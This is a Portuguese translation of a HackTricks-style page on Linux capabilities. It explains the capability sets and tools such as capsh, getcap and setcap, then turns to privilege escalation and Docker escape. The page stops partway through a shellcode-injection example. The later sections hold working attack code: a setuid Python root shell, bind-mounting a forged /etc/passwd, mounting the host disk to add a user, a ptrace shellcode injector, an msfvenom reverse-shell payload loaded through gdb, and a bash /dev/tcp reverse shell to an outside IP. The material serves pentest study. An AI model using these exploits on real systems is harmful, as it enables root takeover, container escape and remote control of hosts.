# <span class="translation-source-anchor" id="linux-capabilities"></span>Capacidades do Linux

{{#include ../../banners/hacktricks-training.md}}

As capacidades do Linux dividem **os privilégios de root em unidades menores e distintas**, permitindo que os processos tenham um subconjunto de privilégios. Isso minimiza os riscos ao evitar a concessão desnecessária de privilégios de root completos.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>O problema:

- Os usuários comuns têm permissões limitadas para operações como abrir sockets raw ou vincular portas da Internet abaixo de 1024; as capacidades podem conceder apenas a operação necessária, em vez de privilégios de root completos.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Conjuntos de capacidades:

O Linux expõe esses conjuntos de capacidades por thread, e o kernel aplica suas restrições quando um processo altera suas credenciais ou executa um arquivo.<sup>[[14]](#references)</sup>

1. **Herdadas (CapInh)**:

   - **Finalidade**: Identifica as capacidades que podem contribuir para o conjunto permitido após `execve()`, quando o arquivo executado tem capacidades de arquivo herdáveis correspondentes.
   - **Funcionalidade**: O conjunto herdável da thread é preservado após `execve()`; por si só, ele não torna essas capacidades efetivas.
   - **Restrições**: A inclusão de uma capacidade nesse conjunto está sujeita às restrições dos conjuntos permitido e de limite.<sup>[[14]](#references)</sup>

2. **Efetivas (CapEff)**:

   - **Finalidade**: Representa as capacidades que um processo está realmente utilizando em determinado momento.
   - **Funcionalidade**: É o conjunto de capacidades que o kernel verifica para conceder permissão para várias operações. Para arquivos, esse conjunto pode ser um sinalizador que indica se as capacidades permitidas do arquivo devem ser consideradas efetivas.
   - **Importância**: O conjunto efetivo é essencial para verificações imediatas de privilégios, atuando como o conjunto ativo de capacidades que um processo pode usar.

3. **Permitidas (CapPrm)**:

   - **Finalidade**: Define o conjunto máximo de capacidades que um processo pode possuir.
   - **Funcionalidade**: Um processo pode elevar uma capacidade do conjunto permitido para o conjunto efetivo, obtendo a possibilidade de usá-la. Também pode descartar capacidades do conjunto permitido.
   - **Limite**: Se uma capacidade for descartada desse conjunto, normalmente não poderá ser restaurada sem executar um arquivo que a conceda ou sem outra transição privilegiada.<sup>[[14]](#references)</sup>

4. **De limite (CapBnd)**:

   - **Finalidade**: Limita as capacidades que um processo pode obter de um arquivo durante `execve()` e as que pode adicionar ao seu conjunto herdável.
   - **Funcionalidade**: O conjunto é herdado através de `fork()` e preservado através de `execve()`; as capacidades podem ser descartadas dele quando o chamador tem `CAP_SETPCAP`.
   - **Caso de uso**: Remover capacidades desnecessárias desse conjunto limita a aquisição de privilégios posteriormente.<sup>[[14]](#references)</sup>

5. **Ambientais (CapAmb)**:
   - **Finalidade**: Permite que determinadas capacidades permaneçam permitidas e efetivas durante a execução de um programa não privilegiado com `execve()`.
   - **Funcionalidade**: capacidades ambientais são adicionadas aos novos conjuntos permitido e efetivo quando o arquivo executado não é privilegiado.
   - **Restrições**: uma capacidade só pode ser ambiental enquanto estiver presente nos conjuntos permitido e herdável; a execução de um arquivo set-user-ID/set-group-ID ou de um arquivo com capacidades limpa o conjunto ambiental.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Capacidades de processos e binários

### <span class="translation-source-anchor" id="processes-capabilities"></span>Capacidades de processos

Para ver as capacidades de um processo específico, use o arquivo **status** no diretório /proc. Como ele fornece mais detalhes, vamos limitar a exibição apenas às informações relacionadas às capacidades do Linux.\
Observe que, para todos os processos em execução, as informações sobre capacidades são mantidas por thread, enquanto as capacidades de arquivo são armazenadas em atributos estendidos `security.capability`.<sup>[[14]](#references)[[15]](#references)</sup>

Você pode encontrar as capacidades definidas em /usr/include/linux/capability.h

Você pode encontrar as capacidades do processo atual em `cat /proc/self/status` ou com `capsh --print`, e as de outros processos em `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

Na maioria dos sistemas, este comando deve retornar cinco linhas de capacidades.<sup>[[15]](#references)</sup>

- CapInh = capacidades herdadas
- CapPrm = capacidades permitidas
- CapEff = capacidades efetivas
- CapBnd = conjunto de limites
- CapAmb = conjunto de capacidades ambientais

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Esses números hexadecimais não fazem sentido. Com o utilitário `capsh`, podemos decodificá-los em nomes de capacidades.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Vamos verificar agora as **capacidades** usadas pelo `ping`:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Embora isso funcione, há outra maneira mais fácil. Para ver as capacidades de um processo em execução, use a ferramenta **getpcaps** seguida pelo ID do processo (PID); ela também aceita uma lista de IDs de processo.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Vamos verificar as capacidades do `tcpdump` depois de conceder ao binário `cap_net_admin` e `cap_net_raw` para capturar o tráfego de rede (`tcpdump` está em execução no processo 9562).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Como você pode ver, as capacidades correspondem aos resultados das duas maneiras de inspecionar um processo. A ferramenta `getpcaps` usa libcap para consultar as capacidades de um processo de destino e as exibe em formato de texto; ela aceita um ou mais PIDs.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>Capacidades de binários

Os binários podem ter capacidades de arquivo que são aplicadas durante a execução. Por exemplo, um binário `ping` pode ter a capacidade `cap_net_raw`.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

Você pode **pesquisar binários com capacidades** usando `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>Removendo capacidades com capsh

Se removermos `CAP_NET_RAW` do conjunto de limites vigente, um programa que precise dessa capacidade não deverá mais poder usá-la.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

Além da saída do próprio _capsh_ , o próprio comando _tcpdump_ também deverá gerar um erro.

> /bin/bash: /usr/sbin/tcpdump: Operação não permitida

O erro mostra que `tcpdump` não pode ser executado com a capacidade de arquivo solicitada após a remoção de `CAP_NET_RAW` do conjunto de limites.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Remover capacidades

Você pode remover as capacidades de um arquivo com `setcap -r`.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Capacidades de usuário

O Linux não atribui capacidades de arquivo diretamente a um usuário de login, mas o módulo PAM `pam_cap` pode definir capacidades herdáveis para sessões autenticadas usando `/etc/security/capability.conf`.<sup>[[16]](#references)</sup> Cada entrada mapeia nomes ou números de capacidades separados por vírgulas para um ou mais nomes de usuário.<sup>[[17]](#references)</sup>
Exemplo de arquivo:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Capacidades de ambiente

A compilação do programa a seguir permite **iniciar um shell bash dentro de um ambiente que fornece capacidades**.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

Dentro do **bash executado pelo binário ambient compilado**, é possível observar as **novas capacidades** (um usuário comum não terá nenhuma capacidade na seção "atual").<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> Você **só pode adicionar capacidades presentes** tanto nos conjuntos permitido quanto herdável.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Binários conscientes de capacidades/binários sem suporte a capacidades

Um binário sem suporte a capacidades é um programa com capacidades de arquivo que não usa libcap para gerenciá-las. Se o bit efetivo do arquivo estiver definido, o kernel habilita as capacidades permitidas do arquivo no conjunto efetivo do processo; a execução pode falhar se o processo não obtiver todas as capacidades permitidas.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Capacidades de serviço

Um serviço do sistema executado como root pode manter capacidades amplas, a menos que seu ambiente de execução as restrinja. Em uma unidade systemd, `User=` seleciona o usuário do serviço e `AmbientCapabilities=` adiciona capacidades nomeadas ao conjunto ambient do processo executado.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Capacidades em contêineres Docker

O Docker inicia contêineres com um conjunto padrão de capacidades que pode ser alterado com `--cap-add` e `--cap-drop`; é possível inspecionar um contêiner de exemplo com `amicontained`.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Escalada de privilégios/fuga de contêiner

As capacidades são úteis quando você **quer restringir seus próprios processos após realizar operações privilegiadas** (por exemplo, depois de configurar o chroot e fazer a associação a um soquete). No entanto, elas podem ser exploradas passando-se comandos ou argumentos maliciosos, que são então executados como root.<sup>[[2]](#references)</sup>

Você pode forçar capacidades de arquivo em programas com `setcap` e consultá-las com `getcap`.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

Para texto de capacidades de arquivo, `+ep` adiciona a capacidade indicada aos conjuntos efetivo e permitido; `-` remove as flags selecionadas.<sup>[[21]](#references)</sup>

Para identificar programas em um sistema ou pasta que tenham capacidades, use `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>Exemplo de exploração

No exemplo a seguir, o binário `/usr/bin/python2.6` é considerado vulnerável a escalada de privilégios:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

**Capacidades** necessárias para que `tcpdump` **permita que qualquer usuário capture pacotes**:

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>O caso especial de um nome de capacidade omitido

No formato de texto do libcap, quando `getcap myelf` informa `myelf =ep`, isso significa que **todas as capacidades** estão marcadas como efetivas e permitidas, sujeitas ao conjunto de limites, ao namespace de usuário e a outras restrições de execução do processo que as executa. O conjunto vazio de capacidades de arquivo é `myelf =` (sem `e` nem `p`); ele é diferente de um arquivo sem atributo de capacidade. Um arquivo `=ep` não altera, por si só, o UID do processo para root, mas um programa capaz de usar `CAP_DAC_READ_SEARCH` ou `CAP_DAC_OVERRIDE` pode ler arquivos que, de outro modo, não seriam acessíveis pelo seu UID Unix. Confirme o modo de arquivo, o namespace e as capacidades efetivas do executável real antes de tratar suas opções de entrada como um caminho privilegiado de leitura de arquivos. Consulte o [formato de texto de capacidades](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) e o [comportamento de valores vazios](https://man7.org/linux/man-pages/man8/getcap.8.html) do libcap.<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** é uma capacidade muito poderosa do Linux, frequentemente equiparada a um nível próximo ao de root devido aos seus amplos **privilégios administrativos**, como montar dispositivos ou manipular recursos do kernel. Embora seja indispensável para contêineres que simulam sistemas inteiros, **`CAP_SYS_ADMIN` apresenta desafios significativos de segurança**, especialmente em ambientes conteinerizados, devido ao potencial de escalada de privilégios e comprometimento do sistema. Portanto, seu uso exige avaliações de segurança rigorosas e gerenciamento cauteloso, com forte preferência por remover essa capacidade de contêineres específicos para aplicações, a fim de seguir o **princípio do menor privilégio** e minimizar a superfície de ataque.<sup>[[14]](#references)</sup>

Para mudanças de namespace, o escopo importa: `setns()` verifica `CAP_SYS_ADMIN` em relação ao namespace de usuário que é proprietário do destino. Entrar em um namespace de montagem também exige `CAP_SYS_CHROOT` no namespace de usuário do processo chamador. Portanto, uma capacidade mantida apenas dentro de um namespace de usuário privado remapeado não concede entrada irrestrita nos namespaces iniciais do host.<sup>[[14]](#references)</sup>

**Exemplo com binário**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Usando Python, você pode montar um arquivo _passwd_ modificado sobre o arquivo _passwd_ real:

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

E, por fim, **monte** o arquivo `passwd` modificado em `/etc/passwd`:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

E você poderá **usar `su` como root** com a senha "password".

**Exemplo com ambiente (escape do Docker)**

Você pode verificar as capacidades habilitadas dentro do contêiner Docker usando:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Na saída anterior, você pode ver que a capacidade SYS_ADMIN está habilitada.<sup>[[14]](#references)</sup>

- **Montagem**

Com acesso adequado ao dispositivo e ao namespace, isso pode permitir que um contêiner Docker **monte um disco do host e acesse seu conteúdo**. O nó de dispositivo deve representar um dispositivo real do host, o cgroup de dispositivos deve permitir o acesso a ele, e a montagem de um sistema de arquivos baseado em blocos requer `CAP_SYS_ADMIN` no namespace de usuário inicial.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Acesso completo**

No método anterior, conseguimos acessar um disco do host.\
Se o host estiver executando um servidor **ssh** , você poderá **criar um usuário no disco montado** e acessá-lo via SSH.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

Leituras e gravações diretas em `/mnt/host` já constituem acesso ao sistema de arquivos do host. O `chroot` final é apenas uma conveniência para caminhos e também requer `CAP_SYS_CHROOT`; não é essa etapa que possibilita a fuga do contêiner.

## CAP_SYS_PTRACE

Com `CAP_SYS_PTRACE`, um processo pode rastrear e inspecionar outros processos visíveis em seu namespace PID. Para atingir processos do host a partir de um contêiner Docker, compartilhe o namespace PID do host com `--pid=host` (ou entre em um namespace que contenha o processo-alvo).<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** concede a capacidade de usar as funcionalidades de depuração e rastreamento de chamadas de sistema fornecidas por `ptrace(2)` e chamadas de acesso à memória entre processos, como `process_vm_readv(2)` e `process_vm_writev(2)`. Embora seja poderosa para fins de diagnóstico e monitoramento, se `CAP_SYS_PTRACE` estiver habilitada sem medidas restritivas, como um filtro seccomp para `ptrace(2)`, ela pode comprometer significativamente a segurança do sistema. Em particular, ela pode ser explorada para contornar outras restrições de segurança, sobretudo as impostas pelo seccomp, como demonstram [provas de conceito (PoC), como esta](https://gist.github.com/thejh/8346f47e359adecd1d53).<sup>[[10]](#references)</sup>

**Exemplo com binário (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**Exemplo com binário (gdb)**

`gdb` com a capacidade `ptrace`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

Uma capacidade em um depurador é apenas um indício para análise. Verifique se o processo atual pode executar esse arquivo específico (incluindo as permissões de grupo e ACL), se `CAP_SYS_PTRACE` está efetiva após a execução, e se um processo-alvo com privilégios mais elevados está visível e pode ser conectado no mesmo namespace PID. `no_new_privs`, uma montagem `nosuid`, o conjunto de limites de capacidades, o Yama, o seccomp ou um LSM podem alterar o resultado. Consulte [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) e a [documentação do Yama no kernel](https://docs.kernel.org/admin-guide/LSM/Yama.html). Enumere metadados de arquivos e processos sem se conectar a um processo-alvo.

Crie um shellcode com msfvenom para injetá-lo na memória via gdb

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Depure um processo root com gdb e copie e cole as linhas do gdb geradas anteriormente:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**Exemplo com ambiente (escape do Docker) - outro abuso do gdb**

Se o **GDB** estiver instalado (ou você puder instalá-lo, por exemplo, com `apk add gdb` ou `apt install gdb`), poderá **depurar um processo visível do host** e fazê-lo chamar a função `system`. Isso requer `CAP_SYS_PTRACE` efetiva no namespace de usuário do processo-alvo e visibilidade do PID do host; **não** requer `CAP_SYS_ADMIN`. O Yama, o estado não descarregável, o seccomp e as políticas de LSM ainda podem impedir a conexão.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

Não será possível ver a saída do comando executado, mas ele será executado por esse processo (assim, obtenha um shell reverso).

> [!WARNING]
> Se aparecer o erro "No symbol "system" in current context.", confira o exemplo anterior sobre carregar um shellcode em um programa usando o gdb.

**Exemplo com ambiente (escape do Docker) - Injeção de shellcode**

Você pode verificar os recursos habilitados dentro do contêiner Docker usando:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

Liste os **processos** em execução no **host** `ps -eaf`
